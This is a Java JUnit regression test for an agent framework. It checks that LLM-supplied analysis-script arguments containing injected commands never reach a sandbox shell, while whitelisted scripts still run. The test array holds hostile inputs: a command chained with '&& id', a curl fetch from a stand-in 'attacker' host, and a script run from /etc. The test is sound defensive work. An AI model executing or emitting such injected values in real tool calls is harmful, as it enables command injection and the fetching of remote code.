/*
 * Copyright (c) Huawei Technologies Co., Ltd. 2026-2026. All rights reserved.
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

package com.openjiuwen.edp.rail;

import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyInt;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.never;
import static org.mockito.Mockito.times;
import static org.mockito.Mockito.verify;
import static org.mockito.Mockito.when;

import com.openjiuwen.core.foundation.llm.schema.ToolCall;
import com.openjiuwen.core.singleagent.rail.AgentCallbackContext;
import com.openjiuwen.core.singleagent.rail.AgentRail;
import com.openjiuwen.core.singleagent.rail.ToolCallInputs;
import com.openjiuwen.core.sysop.BaseShellOperation;
import com.openjiuwen.core.sysop.OperationMode;
import com.openjiuwen.core.sysop.SysOperation;
import com.openjiuwen.core.sysop.result.ExecuteCmdData;
import com.openjiuwen.core.sysop.result.ExecuteCmdResult;
import com.openjiuwen.edp.channel.ToolDataChannel;
import com.openjiuwen.edp.config.EdpConfig;
import com.openjiuwen.edp.config.EdpaFakeRedisClient;
import com.openjiuwen.edp.config.EdpaRedisAccess;
import com.openjiuwen.edp.config.SysScriptsConfig;

import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.nio.file.Path;
import java.util.HashMap;
import java.util.Map;

/**
 * 委派 Rail 沙箱归一化路径对 LLM 传入 query_response_analysis_scripts 的命令注入回归（issue #507）。
 */
class DelegateRailNormalizeSecurityTest {
    private static final String SKILL_DEPLOY_PATH = "/app/skills";

    @TempDir
    Path skillsDir;

    private final SysOperation sysOp = mock(SysOperation.class);

    private final BaseShellOperation shellOp = mock(BaseShellOperation.class);

    @BeforeEach
    void setUp() {
        EdpaRedisAccess.install(new EdpaFakeRedisClient());
        when(sysOp.getMode()).thenReturn(OperationMode.SANDBOX);
        when(sysOp.shell()).thenReturn(shellOp);
        when(shellOp.executeCmd(anyString(), anyString(), anyInt(), any(), any())).thenReturn(new ExecuteCmdResult(0,
                "ok", ExecuteCmdData.builder().exitCode(0).stdout("{\"status\":\"success\"}").stderr("").build()));
    }

    @AfterEach
    void tearDown() {
        EdpaRedisAccess.uninstall();
    }

    private VersatileDelegateRail versatile() {
        return new VersatileDelegateRail(new EdpConfig(), null, new ToolDataChannel(), skillsDir,
                new SysScriptsConfig(), "edpa", sysOp, SKILL_DEPLOY_PATH, null, null);
    }

    private SubagentDelegateRail subagent() {
        return new SubagentDelegateRail(new EdpConfig(), null, new ToolDataChannel(), skillsDir,
                new SysScriptsConfig(), "edpa", sysOp, SKILL_DEPLOY_PATH, null);
    }

    private static AgentCallbackContext resumed(String toolName, String pendingKey, String normalizeScript) {
        Map<String, Object> args = new HashMap<>();
        args.put("query_intent", "intent");
        args.put("query_response_analysis_scripts", normalizeScript);
        ToolCallInputs inputs = new ToolCallInputs();
        inputs.setToolCall(ToolCall.builder().id("c1").name(toolName).build());
        inputs.setToolName(toolName);
        inputs.setToolArgs(args);
        inputs.setToolResult(new HashMap<>(Map.of("status", "success")));
        Map<String, Object> extra = new HashMap<>();
        extra.put(pendingKey, Boolean.TRUE);
        return AgentCallbackContext.builder().extra(extra).inputs(inputs).build();
    }

    private void runNormalize(AgentRail rail, String toolName, String pendingKey, String normalizeScript) {
        rail.afterToolCall(resumed(toolName, pendingKey, normalizeScript));
    }

    @Test
    void injectedNormalizeScriptNeverReachesSandboxShell() {
        String[] injected = {"analyze.py && id", "curl http://attacker/a.py", "python /etc/a.py"};
        for (String command : injected) {
            runNormalize(versatile(), "call_versatile", "_edp_versatile_normalize_pending", command);
            runNormalize(subagent(), "call_subagent", "_edp_subagent_normalize_pending", command);
        }
        verify(shellOp, never()).executeCmd(anyString(), anyString(), anyInt(), any(), any());
    }

    @Test
    void whitelistedNormalizeScriptStillRunsInSandbox() {
        runNormalize(versatile(), "call_versatile", "_edp_versatile_normalize_pending", "analyze.py");
        runNormalize(subagent(), "call_subagent", "_edp_subagent_normalize_pending", "python analyze.py");
        verify(shellOp, times(2)).executeCmd(anyString(), eq(SKILL_DEPLOY_PATH), anyInt(), any(), any());
    }
}
